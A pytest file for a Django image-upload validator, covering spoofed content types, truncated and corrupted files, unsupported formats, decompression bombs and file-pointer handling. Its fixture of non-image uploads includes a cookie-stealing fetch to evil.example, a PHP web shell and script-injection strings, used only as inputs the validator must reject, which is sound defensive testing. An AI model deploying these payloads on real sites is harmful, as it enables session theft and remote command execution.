"""
core/tests/test_validators.py
─────────────────────────────
Tests for core.validators.validate_uploaded_image — the single content-based
check behind every image upload path. Security-relevant: each case documents a
specific way a hostile or broken upload could try to get through.

The endpoint-level tests (proving it is actually called at every upload path)
live in dashboard/tests/test_image_upload_validation.py,
shop/tests/test_review_images.py and shop/tests/test_admin_image_validation.py.
"""

import io
import os
import struct
import zlib
from types import SimpleNamespace

import pytest
from django.core.exceptions import ValidationError
from django.core.files.uploadedfile import (
    InMemoryUploadedFile,
    SimpleUploadedFile,
    TemporaryUploadedFile,
)
from PIL import Image, ImageFile

from core import validators
from core.validators import (
    ALLOWED_IMAGE_FORMATS,
    MAX_IMAGE_PIXELS,
    UploadedImageValidator,
    validate_uploaded_image,
)

# ─── builders ────────────────────────────────────────────────────────────────


def image_bytes(fmt="JPEG", size=(120, 90), mode="RGB", color="red", **save_kw):
    buf = io.BytesIO()
    Image.new(mode, size, color).save(buf, format=fmt, **save_kw)
    return buf.getvalue()


def noisy_bytes(fmt, size=(300, 300)):
    """Incompressible content, so truncation really removes pixel data."""
    buf = io.BytesIO()
    Image.frombytes("RGB", size, os.urandom(size[0] * size[1] * 3)).save(buf, fmt)
    return buf.getvalue()


def upload(data, name="photo.jpg", content_type="image/jpeg"):
    return SimpleUploadedFile(name, data, content_type=content_type)


def png_declaring(width, height):
    """A tiny, structurally valid PNG whose header DECLARES width x height."""

    def chunk(kind, body):
        crc = zlib.crc32(kind + body) & 0xFFFFFFFF
        return struct.pack(">I", len(body)) + kind + body + struct.pack(">I", crc)

    ihdr = struct.pack(">IIBBBBB", width, height, 8, 0, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", ihdr)
        + chunk(b"IDAT", zlib.compress(b"\x00\x00"))
        + chunk(b"IEND", b"")
    )


@pytest.fixture(
    params=[False, True], ids=["strict-pillow", "weasyprint-style-tolerant-pillow"]
)
def pillow_truncation_flag(request, monkeypatch):
    """Run a test with Pillow's process-wide LOAD_TRUNCATED_IMAGES off AND on.

    weasyprint (a project dependency) sets it to True at import, so in production
    the flag's value depends on whether a worker has rendered a PDF yet.
    """
    monkeypatch.setattr(ImageFile, "LOAD_TRUNCATED_IMAGES", request.param)
    return request.param


def code_of(call):
    with pytest.raises(ValidationError) as exc:
        call()
    return exc.value.code


# ─── 1. genuine images pass ──────────────────────────────────────────────────
@pytest.mark.parametrize("fmt", sorted(ALLOWED_IMAGE_FORMATS))
def test_genuine_jpeg_png_webp_pass(fmt):
    f = upload(image_bytes(fmt), f"x.{fmt.lower()}")
    assert validate_uploaded_image(f) is f  # returns the same, untouched file


def test_allowed_formats_are_exactly_jpeg_png_webp():
    assert ALLOWED_IMAGE_FORMATS == {"JPEG", "PNG", "WEBP"}


def test_rgba_png_with_transparency_passes():
    f = upload(image_bytes("PNG", mode="RGBA", color=(0, 0, 0, 0)), "logo.png")
    validate_uploaded_image(f)


# ─── 2. size limit ───────────────────────────────────────────────────────────
def test_file_over_the_limit_is_rejected_with_a_clear_message():
    f = upload(noisy_bytes("PNG", (400, 400)), "big.png", "image/png")  # ~480 KB
    with pytest.raises(ValidationError) as exc:
        validate_uploaded_image(f, max_mb=0.25)
    assert exc.value.code == "image_too_large"
    assert "under 0.25 MB" in exc.value.messages[0]


def test_default_limit_message_names_5_mb():
    too_big = SimpleNamespace(size=5 * 1024 * 1024 + 1)
    with pytest.raises(ValidationError) as exc:
        validate_uploaded_image(too_big)
    assert exc.value.messages == ["Image must be under 5 MB."]


def test_size_is_checked_before_any_parsing():
    # No .seek()/.read() at all: proves the cheap check runs first, so a huge
    # upload is never handed to the image parser.
    too_big = SimpleNamespace(size=11 * 1024 * 1024)
    assert code_of(lambda: validate_uploaded_image(too_big, 10)) == "image_too_large"


def test_file_exactly_at_the_limit_is_accepted():
    data = image_bytes("PNG")
    f = upload(data, "x.png")
    validate_uploaded_image(f, max_mb=len(data) / (1024 * 1024))


# ─── 3. spoofed Content-Type: the vulnerability class this validator closes ──
NOT_IMAGES = {
    "plain text": b"just some text, definitely not an image\n",
    "html": b"<!doctype html><html><body><script>alert(document.cookie)</script></body></html>",
    "javascript": b"fetch('https://evil.example/x?c='+document.cookie)",
    "php": b"<?php system($_GET['c']); ?>",
    "svg with script": (
        b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
    ),
    "zip archive": b"PK\x03\x04" + os.urandom(64),
    "pdf": b"%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF",
    "empty": b"",
    "random bytes": os.urandom(512),
}


@pytest.mark.parametrize("name", NOT_IMAGES)
@pytest.mark.parametrize("claimed", ["image/jpeg", "image/png", "image/webp"])
def test_non_image_content_is_rejected_whatever_the_content_type_claims(name, claimed):
    # The CLIENT chooses both the filename and the Content-Type; here both lie.
    f = upload(NOT_IMAGES[name], "avatar.jpg", content_type=claimed)
    assert f.content_type == claimed
    assert code_of(lambda: validate_uploaded_image(f)) == "invalid_image"


def test_the_content_type_header_is_never_consulted():
    # Reverse direction: a genuine JPEG labelled text/plain / octet-stream is
    # accepted — the decision is made from the bytes alone.
    for claimed in ("text/plain", "application/octet-stream", ""):
        f = upload(image_bytes("JPEG"), "photo.bin", content_type=claimed)
        validate_uploaded_image(f)


def test_a_real_image_whose_content_type_claims_another_image_format_is_judged_by_content():
    # A genuine GIF claiming image/jpeg: rejected for what it IS (GIF), not
    # accepted for what the header says.
    f = upload(image_bytes("GIF"), "x.jpg", content_type="image/jpeg")
    with pytest.raises(ValidationError) as exc:
        validate_uploaded_image(f)
    assert exc.value.code == "unsupported_image_format"
    assert "GIF" in exc.value.messages[0]


def test_image_extension_on_non_image_does_not_help():
    for ext in ("jpg", "jpeg", "png", "webp"):
        f = upload(NOT_IMAGES["html"], f"evil.{ext}", "image/jpeg")
        assert code_of(lambda: validate_uploaded_image(f)) == "invalid_image"


# ─── 4. corrupted / truncated files ──────────────────────────────────────────
@pytest.mark.parametrize("fmt", ["JPEG", "PNG", "WEBP"])
def test_truncated_file_with_valid_magic_bytes_is_rejected(fmt, pillow_truncation_flag):
    full = noisy_bytes(fmt)
    f = upload(full[: int(len(full) * 0.6)], f"cut.{fmt.lower()}")
    assert f.read(4) in (
        b"\xff\xd8\xff\xe0",
        b"\xff\xd8\xff\xe1",
        b"\x89PNG",
        b"RIFF",
        b"\xff\xd8\xff\xdb",
    )
    f.seek(0)
    assert code_of(lambda: validate_uploaded_image(f)) == "invalid_image"


def test_verify_alone_would_let_a_truncated_jpeg_through(monkeypatch):
    monkeypatch.setattr(ImageFile, "LOAD_TRUNCATED_IMAGES", False)
    # Why the validator also fully decodes: Pillow's verify() is effectively a
    # no-op for JPEG. If this ever starts failing, the decode step is redundant;
    # until then it is the only thing that catches truncated JPEGs.
    full = noisy_bytes("JPEG")
    cut = io.BytesIO(full[: int(len(full) * 0.6)])
    Image.open(cut).verify()  # does not raise
    cut.seek(0)
    with pytest.raises(OSError):
        Image.open(cut).load()


def test_the_global_pillow_flag_is_restored_after_every_check(pillow_truncation_flag):
    good = upload(image_bytes("JPEG"))
    validate_uploaded_image(good)
    assert ImageFile.LOAD_TRUNCATED_IMAGES is pillow_truncation_flag
    cut = noisy_bytes("JPEG")
    with pytest.raises(ValidationError):
        validate_uploaded_image(upload(cut[: len(cut) // 2]))
    assert ImageFile.LOAD_TRUNCATED_IMAGES is pillow_truncation_flag


def test_png_with_a_corrupted_chunk_is_rejected():
    data = bytearray(noisy_bytes("PNG"))
    data[len(data) // 2] ^= 0xFF  # flip bits inside the compressed pixel data
    assert code_of(lambda: validate_uploaded_image(upload(bytes(data), "x.png"))) == (
        "invalid_image"
    )


def test_header_only_file_is_rejected():
    assert code_of(lambda: validate_uploaded_image(upload(b"\xff\xd8\xff"))) == (
        "invalid_image"
    )


# ─── 5. valid images in formats we do not accept ─────────────────────────────
@pytest.mark.parametrize(
    "fmt, ext",
    [("GIF", "gif"), ("BMP", "bmp"), ("TIFF", "tiff"), ("ICO", "ico"), ("PPM", "ppm")],
)
def test_valid_image_in_an_unsupported_format_is_rejected_by_name(fmt, ext):
    f = upload(image_bytes(fmt, size=(32, 32)), f"x.{ext}", f"image/{ext}")
    with pytest.raises(ValidationError) as exc:
        validate_uploaded_image(f)
    assert exc.value.code == "unsupported_image_format"
    assert f"Unsupported image format: {fmt}" in exc.value.messages[0]
    assert "Only JPEG, PNG and WebP" in exc.value.messages[0]


def test_animated_gif_is_rejected():
    frames = [Image.new("RGB", (16, 16), c) for c in ("red", "blue")]
    buf = io.BytesIO()
    frames[0].save(buf, "GIF", save_all=True, append_images=frames[1:])
    f = upload(buf.getvalue(), "anim.gif", "image/gif")
    assert code_of(lambda: validate_uploaded_image(f)) == "unsupported_image_format"


# ─── 6. decompression bombs / absurd dimensions ──────────────────────────────
def test_tiny_file_declaring_enormous_dimensions_is_rejected():
    # ~70 bytes of PNG that claim 7000 x 7000 = 49 MP (Pillow itself opens it
    # without complaint, and warns only above ~89 MP).
    data = png_declaring(7000, 7000)
    assert len(data) < 200
    assert 7000 * 7000 > MAX_IMAGE_PIXELS
    assert code_of(lambda: validate_uploaded_image(upload(data, "b.png"))) == (
        "image_dimensions_too_large"
    )


def test_pillows_own_bomb_limit_is_reported_the_same_way():
    # 400 MP: Image.open itself raises DecompressionBombError.
    data = png_declaring(20000, 20000)
    assert code_of(lambda: validate_uploaded_image(upload(data, "b.png"))) == (
        "image_dimensions_too_large"
    )


def test_large_but_reasonable_image_passes():
    f = upload(image_bytes("PNG", size=(4000, 4000), mode="L", color=255), "big.png")
    validate_uploaded_image(f)  # 16 MP


# ─── 7. file pointer handling (seek(0) sequencing) ───────────────────────────
@pytest.mark.parametrize("fmt", ["JPEG", "PNG", "WEBP"])
def test_pointer_is_at_the_start_after_success(fmt):
    f = upload(image_bytes(fmt), f"x.{fmt.lower()}")
    validate_uploaded_image(f)
    assert f.tell() == 0
    assert f.read() == image_bytes(fmt)  # the full, unconsumed content


def test_validation_does_not_depend_on_where_the_pointer_starts():
    data = image_bytes("JPEG")
    f = upload(data)
    f.seek(25)  # e.g. something upstream already read part of the file
    validate_uploaded_image(f)
    assert f.tell() == 0 and f.read() == data


@pytest.mark.parametrize(
    "data",
    [
        pytest.param(b"not an image", id="garbage"),
        pytest.param(image_bytes("GIF"), id="unsupported-format"),
        pytest.param(noisy_bytes("JPEG")[:700], id="truncated"),
        pytest.param(png_declaring(7000, 7000), id="too-many-pixels"),
    ],
)
def test_pointer_is_rewound_even_when_validation_fails(data, pillow_truncation_flag):
    f = upload(data)
    with pytest.raises(ValidationError):
        validate_uploaded_image(f)
    assert f.tell() == 0


def test_validated_file_is_still_fully_readable_by_pillow_afterwards():
    f = upload(image_bytes("PNG", size=(64, 48), color="green"), "x.png")
    validate_uploaded_image(f)
    img = Image.open(f)
    img.load()
    assert img.size == (64, 48) and img.getpixel((0, 0)) == (0, 128, 0)


@pytest.mark.parametrize("kind", ["in_memory", "temporary"])
def test_works_with_both_django_upload_handler_file_types(kind):
    data = image_bytes("JPEG", size=(200, 200))
    if kind == "in_memory":
        f = InMemoryUploadedFile(
            io.BytesIO(data), "image", "p.jpg", "image/jpeg", len(data), None
        )
    else:  # what Django hands over for uploads above FILE_UPLOAD_MAX_MEMORY_SIZE
        f = TemporaryUploadedFile("p.jpg", "image/jpeg", len(data), None)
        f.write(data)
        f.flush()
    validate_uploaded_image(f)
    assert f.tell() == 0 and f.read() == data


# ─── 8. model-field form (admin-only upload paths) ───────────────────────────
class _Stored:
    """Stand-in for a FieldFile already saved to storage."""

    _committed = True
    size = 10**9  # would fail any size check — must never be looked at


def test_model_validator_checks_new_uploads():
    check = UploadedImageValidator(0.25)
    check(upload(image_bytes("PNG"), "x.png"))
    with pytest.raises(ValidationError):
        check(upload(NOT_IMAGES["html"], "x.png", "image/png"))


def test_model_validator_leaves_already_stored_files_alone():
    # Re-running full_clean() on an unrelated admin edit must not start failing
    # because of a legacy file (too large / GIF / missing) that was fine before.
    UploadedImageValidator(1)(_Stored())


def test_model_validator_is_migration_serialisable_and_comparable():
    check = UploadedImageValidator(10)
    path, args, kwargs = check.deconstruct()
    assert path == "core.validators.UploadedImageValidator"
    assert (args, kwargs) == ((10,), {})
    assert check == UploadedImageValidator(10) != UploadedImageValidator(2)
    assert len({check, UploadedImageValidator(10)}) == 1


# ─── 9. per-context limits are deliberate ────────────────────────────────────
def test_per_context_limits():
    assert validators.MAX_IMAGE_SIZE_MB == 5  # the default
    assert validators.AVATAR_MAX_MB == 5
    assert validators.REVIEW_PHOTO_MAX_MB == 5
    assert validators.CATEGORY_IMAGE_MAX_MB == 5
    assert validators.BRAND_LOGO_MAX_MB == 2
    assert validators.PRODUCT_IMAGE_MAX_MB == 10
    assert validators.BLOG_COVER_MAX_MB == 10
